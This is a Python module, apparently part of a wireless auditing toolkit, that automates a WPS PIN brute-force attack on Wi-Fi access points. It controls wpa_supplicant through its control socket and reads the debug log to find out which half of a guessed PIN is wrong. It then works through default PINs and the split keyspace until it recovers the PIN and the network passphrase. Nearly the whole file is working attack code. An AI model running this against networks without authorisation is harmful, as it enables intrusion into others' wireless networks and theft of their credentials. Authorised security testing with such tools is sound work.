"""wpa_supplicant-driven WPS PIN attack (the OneShot approach).

Monitor-mode frame injection (:mod:`atwa_nh.wps.transport`) associates but the
AP never ACKs our EAPOL uplink on many drivers, so the WSC exchange stalls at
Identity. Instead we drive the OS ``wpa_supplicant`` as an external registrar:
it does association, EAP, the WSC crypto and the ACKing for us. We send
``WPS_REG <bssid> <pin>`` over its control socket and read its ``-d`` debug log
to tell success from a wrong PIN half.

Debug-log markers (captured from wpa_supplicant v2.11 against a real AP):

    wlan1: Associated with aa:bb:cc:dd:ee:ff   # station is up
    WPS: Received M1 / Building Message M2 / Received M3 / Building Message M4
    WPS: Received WSC_NACK                      # wrong *first* half (after M4)
    WPS: Received M5                            # first half OK
    WPS: Received WSC_NACK  (after M5/M6)       # wrong *second* half
    WPS: Received M7                            # full success
    WPS: Network Key - hexdump(len=N): ..       # the recovered PSK (with -K)
    WPS: AP Setup Locked                        # lockout

The debug-log parser is pure and unit-tested. :class:`Supplicant` and
:class:`SupplicantAttack` drive a real wpa_supplicant and are hardware paths,
not covered by CI.
"""

from __future__ import annotations

import os
import re
import socket
import subprocess
import tempfile
import threading
import time
from collections.abc import Callable
from enum import Enum

from .attack import WPSAttackResult
from .keyspace import default_pins, first_half_candidates, pin_checksum, second_half_candidates


class WpsRegOutcome(Enum):
    """Result of one ``WPS_REG`` attempt, read from the debug log."""

    SUCCESS = "success"
    WRONG_FIRST = "wrong_first"  # NACK after M4: first PIN half wrong
    WRONG_SECOND = "wrong_second"  # NACK after M6: first half OK, second wrong
    LOCKED = "locked"  # AP setup locked
    ASSOC_FAILED = "assoc_failed"  # never associated
    NO_PROGRESS = "no_progress"  # associated but WSC stalled / timed out


_NETWORK_KEY_RE = re.compile(
    r"Network Key - hexdump\(len=\d+\):\s*([0-9a-fA-F ]+)"
)


def network_key_from_log(log: str) -> str | None:
    """Extract the recovered PSK from a wpa_supplicant ``Network Key`` hexdump.

    Returns the decoded passphrase, or None if no key hexdump is present (or it
    was elided because wpa_supplicant ran without ``-K``).
    """
    match = _NETWORK_KEY_RE.search(log)
    if match is None:
        return None
    hexpart = match.group(1).strip()
    if "[REMOVED]" in log[match.start() : match.start() + 60] or not hexpart:
        return None
    try:
        raw = bytes.fromhex(hexpart.replace(" ", ""))
    except ValueError:
        return None
    return raw.decode("utf-8", "replace")


def parse_wps_reg_log(log: str, bssid: str) -> tuple[WpsRegOutcome, str | None]:
    """Classify one ``WPS_REG`` attempt from its debug-log slice.

    Returns ``(outcome, psk)`` where *psk* is set only on SUCCESS. Grounded in
    real wpa_supplicant v2.11 output; see the module docstring.
    """
    low = log.lower()
    # WSC Configuration Error 15 = "Setup Locked": the AP refuses external-
    # registrar PIN (often ISP firmware), NACKing after M2 before any M3.
    if (
        "ap setup locked" in low
        or "ap-setup-locked" in low
        or "config_error=15" in low
        or "configuration error 15" in low
    ):
        return WpsRegOutcome.LOCKED, None

    psk = network_key_from_log(log)
    if psk is not None or "received m7" in low:
        return WpsRegOutcome.SUCCESS, psk

    associated = f"associated with {bssid.lower()}" in low
    got_m1 = "received m1" in low
    got_m5 = "received m5" in low
    nack = "received wsc_nack" in low or "wps-fail" in low

    if got_m5 and nack:
        return WpsRegOutcome.WRONG_SECOND, None
    if got_m1 and nack:
        return WpsRegOutcome.WRONG_FIRST, None
    if not associated:
        return WpsRegOutcome.ASSOC_FAILED, None
    return WpsRegOutcome.NO_PROGRESS, None


def probe_pin(first_half: str) -> str:
    """A full checksum-valid PIN for *first_half* used to test the first half.

    Second half is fixed ("000" + forced checksum); the attempt reaching M5
    (WRONG_SECOND/SUCCESS) means the first half is correct.
    """
    seven = f"{first_half}000"
    return seven + pin_checksum(seven)


# -- live driver (hardware; not CI) ----------------------------------------

_TERMINAL_MARKERS = (
    "Network Key - hexdump",
    "Received M7",
    "WPS-FAIL",
    "CTRL-EVENT-EAP-FAILURE",
    "CTRL-EVENT-DISCONNECTED",
    "AP Setup Locked",
)


class SupplicantError(RuntimeError):
    """wpa_supplicant could not be started or spoke no WPS."""


class Supplicant:
    """Owns one wpa_supplicant process and its control socket.

    Use as a context manager. The caller is responsible for freeing the
    interface first (e.g. ``airmon-ng check kill``); requires root.
    """

    def __init__(self, iface: str, driver: str = "nl80211,wext") -> None:
        self.iface = iface
        self.driver = driver
        self._dir = tempfile.mkdtemp(prefix="atwa-wps-")
        self._conf = os.path.join(self._dir, "wpa.conf")
        self._ctrl = f"{self._dir}/{iface}"
        self._res = f"{self._dir}/ctrl-res"
        self._proc: subprocess.Popen[str] | None = None
        self._sock: socket.socket | None = None
        self._lines: list[str] = []
        self._reader: threading.Thread | None = None

    def __enter__(self) -> Supplicant:
        with open(self._conf, "w", encoding="utf-8") as handle:
            handle.write(
                f"ctrl_interface={self._dir}\nctrl_interface_group=root\nupdate_config=1\n"
            )
        self._proc = subprocess.Popen(
            [
                "wpa_supplicant", "-K", "-d", f"-D{self.driver}",
                f"-i{self.iface}", f"-c{self._conf}",
            ],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            encoding="utf-8", errors="replace", bufsize=1,
        )
        self._reader = threading.Thread(target=self._pump, daemon=True)
        self._reader.start()
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline:
            if self._proc.poll() is not None:
                raise SupplicantError("wpa_supplicant exited during startup")
            if os.path.exists(self._ctrl):
                break
            time.sleep(0.1)
        else:
            raise SupplicantError("wpa_supplicant control socket never appeared")
        self._sock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self._sock.bind(self._res)
        self._sock.settimeout(2.0)
        reply = self._command("PING")
        if "PONG" not in reply:
            raise SupplicantError(f"wpa_supplicant did not answer PING: {reply!r}")
        return self

    def __exit__(self, *exc: object) -> None:
        try:
            if self._sock is not None:
                self._command("WPS_CANCEL")
        except OSError:
            pass
        if self._sock is not None:
            self._sock.close()
        if self._proc is not None:
            self._proc.terminate()
            try:
                self._proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self._proc.kill()

    def _pump(self) -> None:
        assert self._proc is not None and self._proc.stdout is not None
        for line in self._proc.stdout:
            self._lines.append(line.rstrip("\n"))

    def _command(self, cmd: str) -> str:
        assert self._sock is not None
        self._sock.sendto(cmd.encode(), self._ctrl)
        try:
            data, _ = self._sock.recvfrom(4096)
        except OSError:
            return ""
        return data.decode("utf-8", "replace")

    def wps_reg(self, bssid: str, pin: str, timeout: float = 25.0) -> str:
        """Run one ``WPS_REG`` and return the debug-log slice it produced."""
        start = len(self._lines)
        reply = self._command(f"WPS_REG {bssid} {pin}")
        if "OK" not in reply:
            raise SupplicantError(
                f"wpa_supplicant rejected WPS_REG (no WPS support?): {reply!r}"
            )
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            recent = self._lines[start:]
            if any(any(m in ln for m in _TERMINAL_MARKERS) for ln in recent):
                time.sleep(0.3)  # let the last few lines flush
                break
            time.sleep(0.2)
        return "\n".join(self._lines[start:])


class SupplicantAttack:
    """Two-phase keyspace WPS PIN attack driven by :class:`Supplicant`."""

    def __init__(self, bssid: str, supplicant: Supplicant) -> None:
        self.bssid = bssid.lower()
        self.sup = supplicant

    def run(
        self,
        pins: list[str] | None = None,
        duration: float = 600.0,
        on_progress: Callable[[str], None] | None = None,
        delay: float = 1.0,
    ) -> WPSAttackResult:
        result = WPSAttackResult()
        start = time.monotonic()
        deadline = start + duration
        try:
            if pins is not None:
                self._run_flat(pins, result, deadline, on_progress, delay)
            else:
                self._run_keyspace(result, deadline, on_progress, delay)
        finally:
            result.duration_s = time.monotonic() - start
        return result

    def _attempt(self, pin: str, result: WPSAttackResult) -> WpsRegOutcome:
        result.attempts += 1
        log = self.sup.wps_reg(self.bssid, pin)
        outcome, psk = parse_wps_reg_log(log, self.bssid)
        if outcome is WpsRegOutcome.SUCCESS:
            result.pin = pin
            result.passphrase = psk
            result.messages.append(f"cracked PIN {pin}")
        elif outcome is WpsRegOutcome.LOCKED:
            result.locked = True
            result.messages.append("AP setup locked; stopping")
        return outcome

    def _run_flat(self, pins, result, deadline, on_progress, delay) -> None:
        for i, pin in enumerate(pins):
            if time.monotonic() >= deadline or result.pin or result.locked:
                return
            if i and delay:
                time.sleep(delay)
            if on_progress:
                on_progress(f"trying PIN {pin} ({result.attempts + 1})")
            self._attempt(pin, result)

    def _run_keyspace(self, result, deadline, on_progress, delay) -> None:
        for pin in default_pins(self.bssid):
            if time.monotonic() >= deadline or result.locked:
                return
            if result.attempts and delay:
                time.sleep(delay)
            if on_progress:
                on_progress(f"trying default PIN {pin}")
            if self._attempt(pin, result) is WpsRegOutcome.SUCCESS:
                return

        confirmed: str | None = None
        for fh in first_half_candidates():
            if time.monotonic() >= deadline or result.locked:
                return
            if result.attempts and delay:
                time.sleep(delay)
            if on_progress:
                on_progress(f"probing first half {fh}")
            outcome = self._attempt(probe_pin(fh), result)
            if outcome is WpsRegOutcome.SUCCESS:
                return
            if outcome in (WpsRegOutcome.WRONG_SECOND,):
                confirmed = fh
                result.messages.append(f"first half confirmed: {fh}")
                break
        if confirmed is None:
            if not result.locked:
                result.messages.append("first half not found in keyspace")
            return

        for pin in second_half_candidates(confirmed):
            if time.monotonic() >= deadline or result.pin or result.locked:
                return
            if delay:
                time.sleep(delay)
            if on_progress:
                on_progress(f"trying PIN {pin}")
            self._attempt(pin, result)
